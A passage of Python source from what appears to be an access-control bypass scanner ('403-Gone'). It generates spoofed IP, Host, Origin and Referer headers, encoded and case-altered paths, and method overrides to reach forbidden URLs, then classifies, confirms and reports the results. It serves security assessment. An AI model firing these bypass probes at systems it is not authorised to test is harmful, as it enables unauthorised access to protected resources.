        for ext in (".json", ".html", ".css", ".xml", ".txt"):
            add("suffix " + ext, P + ext)
        add("; index.html suffix", P + ";index.html")
        # backslash variants (IIS/Windows parsers)
        add("backslash before segment", prefix.rstrip("/") + "\\" + S)
        add("encoded backslash %5c", prefix.rstrip("/") + "%5c" + S)
        # wrappers
        add("/%2e prefix wrapper", "/%2e" + P)
    # encoded whitespace / control / delimiter suffixes (parser diagnostics)
    for enc, name in [("%09", "tab"), ("%20", "space"), ("%0a", "newline"),
                      ("%0d", "carriage-return"), ("%00", "null"), ("%23", "encoded-#"),
                      ("%3f", "encoded-?"), ("%2e", "encoded-dot"), ("%ff", "0xff")]:
        add("trailing " + name + " (" + enc + ")", P + enc)
    # deep: Unicode normalization + mid-path delimiter variants
    if getattr(target, "_deep", False) and S:
        fw = fullwidth_encode(S)
        if fw != pct_encode_all(S):
            add("Unicode fullwidth segment (NFKC->ascii)", prefix + fw,
                "tests Unicode normalization differential")
        add("leading dot-slash x2", "/./." + P)
        add("mid-path encoded slash", prefix.rstrip("/") + "%2f." + "/" + S)
        add("tab inside segment (%09)", prefix + S[:1] + "%09" + S[1:] if len(S) > 1 else P + "%09")
    return muts


def gen_encoding(target: Target) -> List[Mutation]:
    P = target.path
    q = target.query
    muts: List[Mutation] = []
    segs = [s for s in P.split("/") if s != ""]
    S = segs[-1] if segs else ""
    if not S:
        return muts
    prefix = P[:len(P) - len(S)]

    def add(label: str, newpath: str, note: str = "") -> None:
        muts.append(Mutation("T-ENC", "encoding", label,
                             _req(target, _with_query(newpath, q)), "encoding", note))

    add("single-encode first char", prefix + pct_encode_first(S), "edge must accept encoded form")
    add("double-encode first char (%25xx)", prefix + double_encode_first(S),
        "requires backend double-decode")
    # mixed: encode first char + uppercase a later char
    mixed = pct_encode_first(S)
    add("mixed encode + case", prefix + mixed.upper() if mixed != S else prefix + S)
    add("fully percent-encode segment", prefix + pct_encode_all(S))
    # double-encode interior slashes of a multi-segment path (%252f)
    inner = [s for s in P.split("/") if s]
    if len(inner) >= 2:
        add("double-encoded slashes (%252f)", "/" + "%252f".join(inner))
    return muts


def gen_method(target: Target, unsafe: bool) -> List[Mutation]:
    P = _with_query(target.path, target.query)
    muts: List[Mutation] = []
    safe = ["HEAD", "OPTIONS", "TRACE"]
    for m in safe:
        muts.append(Mutation("T-METHOD", "method", "method " + m,
                             _req(target, P, method=m), "method:" + m,
                             "safe method (RFC 9110)"))
    # method-override headers on a GET (frontend may route by override)
    for ov in ("X-HTTP-Method-Override", "X-HTTP-Method", "X-Method-Override"):
        for mval in ("PUT", "DELETE"):
            muts.append(Mutation("T-METHOD", "method",
                                 "GET + " + ov + ": " + mval,
                                 _req(target, P, method="GET", headers=[(ov, mval)]),
                                 "method-override", "override header; read-only GET on wire"))
    # _method query convention (read-only probe; appended, original query preserved)
    sep = "&" if target.query else ""
    muts.append(Mutation("T-METHOD", "method", "_method=PUT query",
                         _req(target, _with_query(target.path, target.query + sep + "_method=PUT")),
                         "method-param"))
    # deep: method-casing diagnostics (a case-sensitive ACL vs case-insensitive router)
    if getattr(target, "_deep", False):
        for mcase in ("get", "Get", "gEt"):
            muts.append(Mutation("T-METHOD", "method", "method casing '" + mcase + "'",
                                 _req(target, P, method=mcase), "method-case",
                                 "method-name casing parser differential"))
    if unsafe:
        for m in ("POST", "PUT", "PATCH", "DELETE", "NOT-A-METHOD"):
            risk_note = ("controlled parser diagnostic" if m == "NOT-A-METHOD"
                         else "state-changing method; empty body; behaviour evidence only")
            muts.append(Mutation("T-METHOD", "method", "method " + m,
                                 _req(target, P, method=m), "method:" + m, risk_note))
    return muts


def gen_ip(target: Target) -> List[Mutation]:
    muts: List[Mutation] = []
    P = _with_query(target.path, target.query)
    # prioritized minimal set: loopback + one private per header is enough to start
    priority_values = ["127.0.0.1", "localhost", "192.168.0.1"]
    for hdr in IP_HEADERS:
        for val in priority_values:
            if hdr == "Forwarded":
                hv = "for=" + val
            else:
                hv = val
            muts.append(Mutation("T-IP", "ip", hdr + ": " + val,
                                 _req(target, P, headers=[(hdr, hv)]),
                                 "ip:" + hdr, "trust-header value in header only"))
    # deep: alternative IPv4 representations + IPv6 forms on the two most common
    # trust headers (parser/normalization differential, still header-only)
    if getattr(target, "_deep", False):
        for label, val in ipv4_alt_forms("127.0.0.1"):
            for hdr in ("X-Forwarded-For", "X-Real-IP"):
                muts.append(Mutation("T-IP", "ip", hdr + ": 127.0.0.1 (" + label + ")",
                                     _req(target, P, headers=[(hdr, val)]),
                                     "ip:" + hdr, "IPv4 alt-representation " + label))
        for label, val in ipv6_forms("::1"):
            muts.append(Mutation("T-IP", "ip", "X-Forwarded-For: ::1 (" + label + ")",
                                 _req(target, P, headers=[("X-Forwarded-For", val)]),
                                 "ip:X-Forwarded-For", "IPv6 form " + label))
    return muts


def gen_hopbyhop(target: Target) -> List[Mutation]:
    """Diagnostic: assert a trust header AND list it in Connection so a conforming
    proxy strips it hop-by-hop. A frontend/backend decision change reveals which
    layer honoured it (RFC 9110 sec 7.6.1). Read-only, header-only."""
    muts: List[Mutation] = []
    P = _with_query(target.path, target.query)
    muts.append(Mutation("T-HOP", "hopbyhop",
                         "X-Forwarded-For via hop-by-hop Connection",
                         _req(target, P, headers=[("X-Forwarded-For", "127.0.0.1"),
                                                  ("Connection", "close, X-Forwarded-For")]),
                         "hopbyhop", "proxy may strip the header; backend may still honour it"))
    muts.append(Mutation("T-HOP", "hopbyhop",
                         "conflicting duplicate X-Forwarded-For (public, then loopback)",
                         _req(target, P, headers=[("X-Forwarded-For", "8.8.8.8"),
                                                  ("X-Forwarded-For", "127.0.0.1")]),
                         "hopbyhop", "which duplicate value wins is a parser differential"))
    return muts


def gen_host(target: Target) -> List[Mutation]:
    muts: List[Mutation] = []
    P = _with_query(target.path, target.query)
    host = target.host
    parts = host.split(".")
    apex = ".".join(parts[-2:]) if len(parts) > 2 else host
    candidates = ["localhost", "127.0.0.1", apex if apex != host else None]
    for cand in candidates:
        if not cand:
            continue
        muts.append(Mutation("T-HOST", "host", "Host: " + cand,
                             _req(target, P, headers=[("Host", cand)]),
                             "host", "SNI preserved to original; HTTP Host overridden"))
    # X-Forwarded-Host
    muts.append(Mutation("T-HOST", "host", "X-Forwarded-Host: localhost",
                         _req(target, P, headers=[("X-Forwarded-Host", "localhost")]),
                         "host"))
    # duplicate Host (raw diagnostic)
    muts.append(Mutation("T-HOST", "host", "duplicate Host (original + localhost)",
                         _req(target, P, headers=[("Host", target.authority), ("Host", "localhost")]),
                         "host", "parser diagnostic; 400/421/431 = parser evidence"))
    # deep: conflicting duplicate Host (localhost first) + absolute-form authority conflict
    if getattr(target, "_deep", False):
        muts.append(Mutation("T-HOST", "host", "duplicate Host (localhost first, then original)",
                             _req(target, P, headers=[("Host", "localhost"), ("Host", target.authority)]),
                             "host", "which Host the backend trusts is a parser differential"))
        muts.append(Mutation("T-HOST", "host", "absolute-form target with conflicting Host",
                             _req(target, P, headers=[("Host", "localhost")], absolute_form=True),
                             "host", "authority in request-target vs Host header disagreement"))
    return muts


def gen_ua(target: Target) -> List[Mutation]:
    muts: List[Mutation] = []
    P = _with_query(target.path, target.query)
    for name, profile in BROWSER_PROFILES.items():
        muts.append(Mutation("T-UA", "ua", "UA profile: " + name,
                             _req(target, P, headers=list(profile)),
                             "ua:" + name, "coherent client profile"))
    return muts


def gen_origin(target: Target) -> List[Mutation]:
    muts: List[Mutation] = []
    P = _with_query(target.path, target.query)
    vals = [target.origin, "http://localhost", "https://127.0.0.1", "null",
            "http://" + target.host]
    seen = set()
    for v in vals:
        if v in seen:
            continue
        seen.add(v)
        muts.append(Mutation("T-ORIGIN", "origin", "Origin: " + v,
                             _req(target, P, headers=[("Origin", v)]),
                             "origin", "status/body change required (CORS header != bypass)"))
    return muts


def gen_referer(target: Target) -> List[Mutation]:
    muts: List[Mutation] = []
    P = _with_query(target.path, target.query)
    blocked = target.origin + target.path
    vals = [blocked, target.origin + "/", "http://" + target.host + target.path,
            "https://127.0.0.1" + target.path, "http://localhost" + target.path]
    seen = set()
    for v in vals:
        if v in seen:
            continue
        seen.add(v)
        muts.append(Mutation("T-REFERER", "referer", "Referer: " + v,
                             _req(target, P, headers=[("Referer", v)]),
                             "referer", "self/blocked-path referrer"))
    return muts


def gen_forwarded(target: Target) -> List[Mutation]:
    muts: List[Mutation] = []
    P = _with_query(target.path, target.query)
    combos = [
        [("X-Forwarded-Proto", "https")],
        [("X-Forwarded-Port", "443")],
        [("X-Forwarded-Host", target.host)],
        [("Forwarded", "for=127.0.0.1;proto=https;host=" + target.host)],
        [("X-Forwarded-Proto", "http"), ("X-Forwarded-Port", "80")],
    ]
    for combo in combos:
        label = ", ".join(k + ": " + v for k, v in combo)
        muts.append(Mutation("T-FWD", "forwarded", label,
                             _req(target, P, headers=list(combo)), "forwarded"))
    return muts


def gen_version(target: Target, http2: bool) -> List[Mutation]:
    muts: List[Mutation] = []
    P = _with_query(target.path, target.query)
    muts.append(Mutation("T-VER", "version", "HTTP/1.0 request",
                         _req(target, P, version="HTTP/1.0"), "version:1.0"))
    if http2 and _HAVE_HTTPX:
        muts.append(Mutation("T-VER", "version", "HTTP/2 request",
                             _req(target, P), "version:2", use_http2=True))
    return muts


def gen_absform(target: Target) -> List[Mutation]:
    P = _with_query(target.path, target.query)
    return [Mutation("T-ABSFORM", "path", "absolute-form request target",
                     _req(target, P, absolute_form=True), "absform",
                     "proxy routing/parser diagnostic")]

# =============================================================================
# SECTION 11. Endpoint semantics (input to severity, NOT proof)
# =============================================================================
SENSITIVE_KEYWORDS = [
    "admin", "administrator", "manage", "internal", "staff", "debug", "console",
    "dashboard", "config", "backup", "private", "secret", "actuator", "metrics",
    "health", "api", "graphql", "upload", "download", "settings", "root", "sudo",
    "superuser", "flag", "key", "token", "credential", "password",
]
HIGH_SENSITIVITY = {"admin", "administrator", "internal", "actuator", "config",
                    "backup", "secret", "credential", "password", "sudo", "superuser",
                    "console", "debug"}


def endpoint_semantics(path: str) -> List[str]:
    low = path.lower()
    return [kw for kw in SENSITIVE_KEYWORDS if kw in low]


# =============================================================================
# SECTION 12. Hypothesis engine (H1..Hn, dynamic confidence)
# =============================================================================
@dataclass
class Hypothesis:
    hid: str
    statement: str
    families: List[str]
    confidence: float
    prior: float = 0.0
    rationale: str = ""
    supporting_evidence: List[str] = field(default_factory=list)
    contradicting_evidence: List[str] = field(default_factory=list)
    confidence_history: List[Tuple[float, str]] = field(default_factory=list)

    def __post_init__(self) -> None:
        if not self.prior:
            self.prior = self.confidence
        if not self.confidence_history:
            self.confidence_history = [(round(self.confidence, 3), "prior")]

    def bump(self, delta: float, reason: str) -> None:
        self.confidence = max(0.0, min(1.0, self.confidence + delta))
        if reason:
            self.rationale = reason
            if delta > 0:
                self.supporting_evidence.append(reason)
            elif delta < 0:
                self.contradicting_evidence.append(reason)
        self.confidence_history.append((round(self.confidence, 3), reason or "update"))


class HypothesisEngine:
    def __init__(self) -> None:
        self.hyps: Dict[str, Hypothesis] = {}

    def snapshot(self) -> Dict[str, float]:
        """A genuine point-in-time copy of every hypothesis confidence."""
        return {hid: round(h.confidence, 3) for hid, h in self.hyps.items()}

    @staticmethod
    def format_state(snap: Dict[str, float], top: int = 4) -> str:
        items = sorted(snap.items(), key=lambda kv: kv[1], reverse=True)[:top]
        return "; ".join("%s=%.2f" % (k, v) for k, v in items)

    @staticmethod
    def diff_states(before: Dict[str, float], after: Dict[str, float]) -> str:
        moved = []
        for hid, av in after.items():
            bv = before.get(hid, av)
            if abs(av - bv) >= 0.01:
                moved.append("%s %.2f->%.2f" % (hid, bv, av))
        return ", ".join(moved) if moved else "no change"

    def seed(self, signals: List[TechSignal], calib: Calibration,
             semantics: List[str], target: Target) -> None:
        edge_block = bool(signals) and any(s.category in ("waf", "cdn") for s in signals)
        is_iis = has_tech(signals, "iis")
        is_nginx = has_tech(signals, "nginx")
        proxyish = edge_block or has_tech(signals, "envoy") or has_tech(signals, "elb") or has_tech(signals, "cloudfront")

        def add(hid, stmt, fams, base, rat):
            self.hyps[hid] = Hypothesis(hid, stmt, fams, base, rationale=rat)

        add("H1", "Edge/WAF blocks canonical path but backend may normalise it differently.",
            ["path", "encoding"], 0.55 + (0.2 if edge_block else 0.0),
            "WAF/CDN edge detected" if edge_block else "default path-parser hypothesis")
        add("H2", "Access control may trust client-supplied IP headers.",
            ["ip", "forwarded"], 0.4 + (0.1 if proxyish else 0.0),
            "proxy/edge architecture suspected" if proxyish else "generic")
        add("H3", "Access control may trust Origin/Referer.",
            ["origin", "referer"], 0.35 + (0.1 if edge_block else 0.0), "")
        add("H4", "Frontend and backend disagree on request method.",
            ["method"], 0.4, "")
        add("H5", "Frontend and backend disagree on path case.",
            ["path"], 0.3 + (0.25 if is_iis else 0.0),
            "IIS/Windows parser detected" if is_iis else "case-insensitive FS unlikely by default")
        add("H6", "Frontend and backend disagree on encoded characters.",
            ["encoding", "path"], 0.45 + (0.15 if edge_block else 0.0), "")
        add("H7", "Frontend and backend disagree on semicolon/path-parameter interpretation.",
            ["path"], 0.35 + (0.2 if (has_tech(signals, "tomcat") or has_tech(signals, "java")) else 0.0),
            "Java/Tomcat path-param semantics" if has_tech(signals, "tomcat") else "")
        add("H8", "Proxy and backend disagree on HTTP version / request-target.",
            ["version", "path"], 0.3 + (0.1 if proxyish else 0.0), "")
        add("H9", "Frontend recognises the Host differently from the backend.",
            ["host"], 0.3 + (0.1 if proxyish else 0.0), "")
        add("H10", "Backend honours X-Original-URL / X-Rewrite-URL while frontend filters the visible URL.",
            ["rewrite"], 0.4 + (0.2 if proxyish else 0.0),
            "frontend-filter + proxy/backend suspected" if proxyish else "")
        add("H11", "Access control may be dependent on client classification (UA).",
            ["ua"], 0.25, "")

    def families_priority(self) -> Dict[str, float]:
        """Max hypothesis confidence touching each family."""
        pri: Dict[str, float] = {}
        for h in self.hyps.values():
            for fam in h.families:
                pri[fam] = max(pri.get(fam, 0.0), h.confidence)
        return pri

    def update_for_family(self, family: str, delta: float, reason: str) -> None:
        for h in self.hyps.values():
            if family in h.families:
                h.bump(delta, reason)


# =============================================================================
# SECTION 13. Technique selection (adaptive, evidence-driven)
# =============================================================================
@dataclass
class Selection:
    selected: List[Tuple[Technique, float, str]]       # technique, priority, rationale
    skipped: List[Tuple[Technique, str]]               # technique, reason


def select_techniques(ctx: "ScanContext") -> Selection:
    hp = ctx.hypotheses.families_priority()
    signals = ctx.signals
    selected: List[Tuple[Technique, float, str]] = []
    skipped: List[Tuple[Technique, str]] = []
    for t in TECHNIQUES:
        # explicit include/exclude filters
        if ctx.cfg.only_techniques and t.family not in ctx.cfg.only_techniques and t.technique_id not in ctx.cfg.only_techniques:
            skipped.append((t, "excluded by --technique filter"))
            continue
        if ctx.cfg.exclude_techniques and (t.family in ctx.cfg.exclude_techniques or t.technique_id in ctx.cfg.exclude_techniques):
            skipped.append((t, "excluded by --exclude filter"))
            continue
        # prerequisite reasoning
        reason = ""
        if t.family == "path" and t.technique_id == "T-PATH":
            reason = ctx.hypotheses.hyps["H1"].rationale or "path-parser differential is the primary 403 axis"
        elif t.technique_id == "T-ABSFORM":
            if not ctx.cfg.deep:
                skipped.append((t, "absolute-form is a deep-mode proxy diagnostic"))
                continue
            reason = "deep mode: proxy routing diagnostic"
        elif t.family == "host" and t.technique_id == "T-HOST":
            reason = ctx.hypotheses.hyps["H9"].rationale or "host-routing discrepancy"
        elif t.family == "ua":
            if ctx.hypotheses.hyps["H11"].confidence < 0.2 and not ctx.cfg.deep:
                skipped.append((t, "no evidence block depends on client classification"))
                continue
            reason = "client-classification trust check"
        elif t.technique_id == "T-HOP":
            proxyish = any(s.category in ("waf", "cdn") for s in signals) or has_tech(signals, "envoy")
            if not ctx.cfg.deep and not proxyish:
                skipped.append((t, "hop-by-hop/duplicate-header diagnostic needs proxy evidence or --deep"))
                continue
            reason = ("proxy/edge detected -> hop-by-hop + duplicate trust-header differential"
                      if proxyish else "deep mode: hop-by-hop / duplicate trust-header diagnostic")
        elif t.technique_id == "T-SMUGGLE":
            if not ctx.cfg.deep:
                skipped.append((t, "parser-differential research detection is deep-mode only"))
                continue
            reason = "deep mode: research-relevance detection (manual)"
        elif t.technique_id == "T-VER":
            reason = "HTTP version differential axis"
        else:
            reason = ""
        pri = hp.get(t.family, 0.3) * 0.6 + t.confidence_prior * 0.4
        # tech-specific nudges
        if t.family == "encoding" and any(s.category in ("waf", "cdn") for s in signals):
            pri += 0.1
        if t.technique_id == "T-PATH" and has_tech(signals, "iis"):
            pri += 0.1
        if not reason:
            reason = "prior=%.2f, hypothesis-priority=%.2f" % (t.confidence_prior, hp.get(t.family, 0.3))
        selected.append((t, round(pri, 3), reason))
    selected.sort(key=lambda x: x[1], reverse=True)
    return Selection(selected=selected, skipped=skipped)

# =============================================================================
# SECTION 14. Scan configuration + context + audit trail
# =============================================================================
@dataclass
class ScanConfig:
    timeout: float = DEFAULT_TIMEOUT
    retries: int = DEFAULT_RETRIES
    rate: float = 0.0
    concurrency: int = DEFAULT_CONCURRENCY
    max_requests: int = DEFAULT_GLOBAL_BUDGET
    per_target_budget: int = DEFAULT_PER_TARGET_BUDGET
    deep: bool = False
    quick: bool = False
    unsafe_methods: bool = False
    http2: bool = False
    verify_tls: bool = False
    allow_private: bool = False
    proxy: Optional[str] = None
    replay: int = REPLAY_STANDARD
    verbose: bool = False
    extra_headers: List[Tuple[str, str]] = field(default_factory=list)
    only_techniques: List[str] = field(default_factory=list)
    exclude_techniques: List[str] = field(default_factory=list)
    per_family_cap: int = 120
    default_scheme: str = "https"
    progress: bool = True      # live per-technique output to stderr
    quiet: bool = False        # suppress live progress entirely


@dataclass
class AuditEntry:
    request_id: int
    technique_id: str
    family: str
    mutation: str
    status_transition: str
    state: str
    decision: str
    timestamp: str = ""
    parent_hypothesis: str = ""
    pre_state: str = ""
    post_state: str = ""
    confidence_delta: str = ""
    rationale: str = ""


@dataclass
class ScanContext:
    target: Target
    cfg: ScanConfig
    engine: Engine
    signals: List[TechSignal] = field(default_factory=list)
    calib: Calibration = field(default_factory=Calibration)
    hypotheses: HypothesisEngine = field(default_factory=HypothesisEngine)
    semantics: List[str] = field(default_factory=list)
    audit: List[AuditEntry] = field(default_factory=list)
    audit_log_sink: List[Dict[str, Any]] = field(default_factory=list)
    _rid: int = 0

    def next_rid(self) -> int:
        self._rid += 1
        return self._rid


# =============================================================================
# SECTION 15. Transition classifier (multi-signal, FP-defended)
# =============================================================================
def classify_transition(ctx: ScanContext, mut: Mutation, resp: HttpResponse
                        ) -> Tuple[str, str, Fingerprint, List[str], str]:
    """Map a response to a finding STATE using the semantic label as the backbone.
    Returns (state, reason, fingerprint, fp_checks, semantic_label)."""
    checks: List[str] = []
    if resp.error:
        return STATE_ERROR, "transport error: " + str(resp.error), Fingerprint(), checks, SEM_ERROR
    fp = Fingerprint.from_response(resp)
    label, why = ctx.calib.classify_semantics(resp, fp)
    st = resp.status
    if label == SEM_RATE_LIMIT:
        return STATE_RATE_LIMIT, "429 rate-limited (edge behaviour)", fp, checks, label
    if label == SEM_CDN_ERROR:
        return STATE_PARSER, ("%d origin/edge error (not a bypass)" % st), fp, checks, label
    if st == 500 or (st >= 500 and label == SEM_GENERIC_ERROR):
        return STATE_PARSER, ("%d origin/parser error (not a bypass)" % st), fp, checks, label
    if st == 403:
        return STATE_NO_CHANGE, "403 -> 403 (no change)", fp, checks, label
    if st == 401:
        return STATE_NO_CHANGE, "401 authentication-layer difference (not a bypass)", fp, checks, label
    if st == 405:
        return STATE_NO_CHANGE, "405 method not allowed (not a bypass)", fp, checks, label
    if st in (400, 431, 421):
        return STATE_PARSER, ("%d parser rejection/protocol behaviour (not a bypass)" % st), fp, checks, label
    if st in (404, 410):
        return STATE_ROUTING, ("%d parser/routing variation (not a bypass)" % st), fp, checks, label
    if st in (301, 302, 303, 307, 308):
        if label == SEM_LOGIN:
            return STATE_AUTH_REDIRECT, "redirect to authentication endpoint (not a bypass)", fp, checks, label
        return STATE_ROUTING, "redirect (" + str(st) + ") to " + (resp.header("location") or "")[:120], fp, checks, label
    if st in (200, 201, 206, 204):
        if label in FP_LABELS:
            checks.append(label + ": " + why)
            return STATE_FP, label + " false positive (" + why + ")", fp, checks, label
        # genuine distinct 2xx where 403 was expected
        return STATE_INTERESTING, ("%d TARGET_LIKE content where 403 was expected" % st), fp, checks, label
    return STATE_NO_CHANGE, "no meaningful change (%d)" % st, fp, checks, label


def is_distinct_candidate(state: str) -> bool:
    return state == STATE_INTERESTING


# =============================================================================
# SECTION 16. Confirmation engine (two-phase: discovery -> replay)
# =============================================================================
def confirm_candidate(ctx: ScanContext, mut: Mutation, first_fp: Fingerprint,
                      replays: int) -> Tuple[List[ReplayResult], bool]:
    results: List[ReplayResult] = []
    stable = True
    for _ in range(max(0, replays)):
        resp = ctx.engine.send(ctx.target, mut.request, use_http2=mut.use_http2)
        if resp.error:
            results.append(ReplayResult(0, "", "", stable=False))
            stable = False
            continue
        fp = Fingerprint.from_response(resp)
        # stable if status matches AND body is the same page (exact, or equal after
        # volatile-token normalization so dynamic ids on a real resource don't flap)
        same = (fp.status == first_fp.status and
                (fp.body_sha256 == first_fp.body_sha256 or
                 fp.norm_body_sha256 == first_fp.norm_body_sha256))
        results.append(ReplayResult(fp.status, fp.body_sha256,
                                    fp.content_type, stable=same))
        if not same:
            stable = False
    return results, stable


# =============================================================================
# SECTION 17. Severity + confidence (kept strictly independent)
# =============================================================================
def severity_for(ctx: ScanContext, state: str, fp: Fingerprint) -> str:
    """Severity depends on resource sensitivity + evidence, never on confidence,
    and never purely on a URL name."""
    if state not in (STATE_CONFIRMED, STATE_LIKELY, STATE_METHOD_EVIDENCE, STATE_TENTATIVE):
        return SEV_INFO
    sem = set(ctx.semantics)
    high = bool(sem & HIGH_SENSITIVITY)
    # information actually exposed: distinct 2xx with non-trivial body
    exposed = fp.status in (200, 201, 206) and fp.body_length > 64 and not fp.json_like
    data_like = fp.json_like or fp.content_type in ("application/json", "text/csv", "application/xml")
    anonymous = True  # 403-Gone does not supply credentials
    if state == STATE_METHOD_EVIDENCE:
        # method-behaviour evidence is not proof of state-changing exploitation
        return SEV_MEDIUM if high else SEV_LOW
    if state == STATE_TENTATIVE:
        return SEV_LOW
    # confirmed / likely access to the returned representation
    if high and (exposed or data_like):
        return SEV_HIGH
    if high:
        return SEV_MEDIUM
    if exposed or data_like:
        return SEV_MEDIUM
    return SEV_LOW


def confidence_for(stable: bool, replays_done: int, distinct: bool,
                   single_variable: bool, two_step_proven: bool,
                   method_evidence: bool) -> Tuple[str, str]:
    """Returns (confidence, state_hint)."""
    if not distinct:
        return CONF_LOW, STATE_INTERESTING
    if method_evidence:
        if stable and replays_done >= REPLAY_STANDARD:
            return CONF_HIGH, STATE_METHOD_EVIDENCE
        return CONF_MEDIUM, STATE_METHOD_EVIDENCE
    if stable and replays_done >= REPLAY_HIGH_VALUE and single_variable:
        return CONF_CONFIRMED, STATE_CONFIRMED
    if stable and replays_done >= REPLAY_STANDARD:
        if single_variable or two_step_proven:
            return CONF_HIGH, STATE_LIKELY
        return CONF_HIGH, STATE_LIKELY
    if stable:
        return CONF_MEDIUM, STATE_LIKELY
    return CONF_MEDIUM, STATE_TENTATIVE


# =============================================================================
# SECTION 18. Root-cause mapping + "why it matters"
# =============================================================================
ROOT_CAUSE = {
    "path": "Path normalization / URL-matching discrepancy between the enforcing and routing components",
    "encoding": "Encoding differential (edge accepts an encoded form the backend decodes differently)",
    "method": "Method-based access-control gap",
    "ip": "Trusted client-IP header misconfiguration",
    "host": "Host/authority routing discrepancy",
    "ua": "Client-classification (User-Agent) based trust",
    "origin": "Origin-based trust misconfiguration",
    "referer": "Referer-based trust misconfiguration",
    "rewrite": "Frontend/backend URL-rewrite header routing mismatch (X-Original-URL / X-Rewrite-URL)",
    "forwarded": "Forwarding/proto/port trust-boundary misconfiguration",
    "version": "HTTP-version parser/routing differential",
    "smuggling": "Frontend/backend parser differential (research relevance)",
    "hopbyhop": "Hop-by-hop / duplicate trust-header interpretation disagreement between proxy and backend",
}

WHY_MATTERS = {
    "path": "A protected resource becomes reachable through an alternate path representation "
            "even though the canonical URL returns 403, indicating the component that enforces "
            "the 403 and the component that routes the request normalise the path differently.",
    "encoding": "The edge accepted an encoded representation that a downstream component decoded "
                "back to the protected path, bypassing the 403 rule without changing the effective resource.",
    "method": "Access control differs by HTTP method; this is method-behaviour evidence that the "
              "authorization check may not cover all methods uniformly. It is not proof of a "
              "successful state-changing operation.",
    "ip": "The application appears to trust a client-controlled IP header for access decisions, "
          "so any client that sets the header is treated as trusted.",
    "host": "Access/routing decisions appear bound to the Host/authority value, which a client controls.",
    "ua": "Access control appears dependent on client classification, which a client fully controls.",
    "origin": "The application appears to grant access based on a client-supplied Origin value.",
    "referer": "The application appears to grant access based on a client-supplied Referer value.",
    "rewrite": "The backend honours a URL-rewrite header while the frontend only filters the visible URL, "
               "so the protected resource is reachable by routing to it via the header.",
    "forwarded": "A forwarding/proto/port trust signal changes the access decision, indicating a "
                 "misconfigured trust boundary between edge and origin.",
    "version": "The protected resource responds differently on another HTTP version, indicating a "
               "frontend/backend parsing or routing differential.",
    "smuggling": "Evidence of frontend/backend parser disagreement that may warrant manual investigation "
                 "for request-target ambiguity; not auto-exploited.",
    "hopbyhop": "A trust header the edge should strip (or one duplicated with conflicting values) still "
                "changes the access decision downstream, revealing a proxy/backend trust-boundary gap.",
}

# =============================================================================
# SECTION 19. PoC / reproduction helpers
# =============================================================================
def build_curl(target: Target, req: HttpRequest) -> str:
    parts = ["curl", "-sS", "-k", "-i", "--path-as-is"]
    if req.http_version == "HTTP/1.0":
        parts.append("--http1.0")
    elif req.http_version == "HTTP/1.1":
        parts.append("--http1.1")
    if req.method != "GET":
        parts += ["-X", req.method]
    for k, v in req.headers:
        if k.lower() == "host":
            parts += ["-H", "'Host: " + v + "'"]
        else:
            parts += ["-H", "'" + k + ": " + redact_header(k, v) + "'"]
    url = target.scheme + "://" + target.authority + req.raw_target
    parts.append("'" + url + "'")
    return " ".join(parts)


def build_raw_http(target: Target, req: HttpRequest) -> str:
    rt = req.raw_target
    if req.absolute_form:
        rt = target.scheme + "://" + target.authority + req.raw_target
    lines = [req.method + " " + rt + " " + req.http_version]
    has_host = any(k.lower() == "host" for k, _ in req.headers)
    if not has_host:
        lines.append("Host: " + target.authority)
    for k, v in req.headers:
        lines.append(k + ": " + redact_header(k, v))
    return "\n".join(lines) + "\n\n"


# =============================================================================
# SECTION 20. Target report container
# =============================================================================
@dataclass
class TargetReport:
    target_url: str
    eligible: bool
    skip_reason: str = ""
    baseline: Optional[Fingerprint] = None
    signals: List[TechSignal] = field(default_factory=list)
    selection: Optional[Selection] = None
    hypotheses: List[Hypothesis] = field(default_factory=list)
    findings: List[Evidence] = field(default_factory=list)
    clusters: Dict[str, List[Evidence]] = field(default_factory=dict)
    requests_sent: int = 0
    investigations: List[Dict[str, Any]] = field(default_factory=list)   # concise per-mutation log
    audit: List[AuditEntry] = field(default_factory=list)                # rich pre/post audit trail
    notes: List[str] = field(default_factory=list)


# =============================================================================
# SECTION 21. Scanner (orchestration / the brain in motion)
# =============================================================================
class Scanner:
    def __init__(self, cfg: ScanConfig, engine: Engine):
        self.cfg = cfg
        self.engine = engine
        self._fid = 0

    def _new_fid(self) -> str:
        self._fid += 1
        return "403G-%04d" % self._fid

    # ---- live progress (stderr) ---------------------------------------------
    def _progress(self, msg: str) -> None:
        if self.cfg.progress and not self.cfg.quiet:
            eprint(msg)

    @staticmethod
    def _transition_colour(state: str) -> str:
        return {
            STATE_CONFIRMED: C.RED + C.BOLD, STATE_LIKELY: C.RED,
            STATE_METHOD_EVIDENCE: C.MAGENTA, STATE_TENTATIVE: C.YELLOW,
            STATE_INTERESTING: C.YELLOW, STATE_FP: C.GREY, STATE_NO_CHANGE: C.GREY,
            STATE_PARSER: C.BLUE, STATE_ROUTING: C.BLUE, STATE_AUTH_REDIRECT: C.BLUE,
            STATE_RATE_LIMIT: C.YELLOW, STATE_ERROR: C.GREY,
        }.get(state, "")

    def _progress_probe(self, idx: int, total: int, mut: "Mutation",
                        transition: str, state: str, label: str) -> None:
        if not self.cfg.progress or self.cfg.quiet:
            return
        col = self._transition_colour(state)
        line = ("  " + C.GREY + ("[%3d/%-3d]" % (idx, total)) + C.RESET
                + " " + C.CYAN + ("%-9s" % mut.technique_id) + C.RESET
                + " " + ("%-40s" % mut.label[:40])
                + " " + col + ("%-12s" % transition) + C.RESET
                + " " + col + state + C.RESET
                + (("  " + C.GREY + label + C.RESET) if label and state in
                   (STATE_FP, STATE_INTERESTING) else ""))
        eprint(line)

    # ---- baseline eligibility gate -------------------------------------------
    def _baseline_gate(self, ctx: ScanContext) -> Tuple[bool, str, List[HttpResponse]]:
        t = ctx.target
        base_req = HttpRequest(method="GET", raw_target=t.path_query())
        r1 = self.engine.send(t, base_req)
        r2 = self.engine.send(t, base_req)
        head = self.engine.send(t, HttpRequest(method="HEAD", raw_target=t.path_query()))
        resps = [r for r in (r1, r2, head) if r is not None]
        if r1.error and r2.error:
            return False, "SKIPPED - target unreachable (" + (r1.error or "") + ")", resps
        s1, s2 = r1.status, r2.status
        if s1 == 403 and s2 == 403:
            if not baseline_body_stable(r1.body or b"", r2.body or b""):
                return False, "UNSTABLE BASELINE - 403 body not reproducible across samples", resps
            return True, "", resps
        if 403 in (s1, s2) and s1 != s2:
            return False, ("UNSTABLE BASELINE - canonical target returned %s then %s" % (s1, s2)), resps
        return False, ("SKIPPED - canonical target is not consistently 403 (saw %s/%s)" % (s1, s2)), resps

    # ---- calibration ---------------------------------------------------------
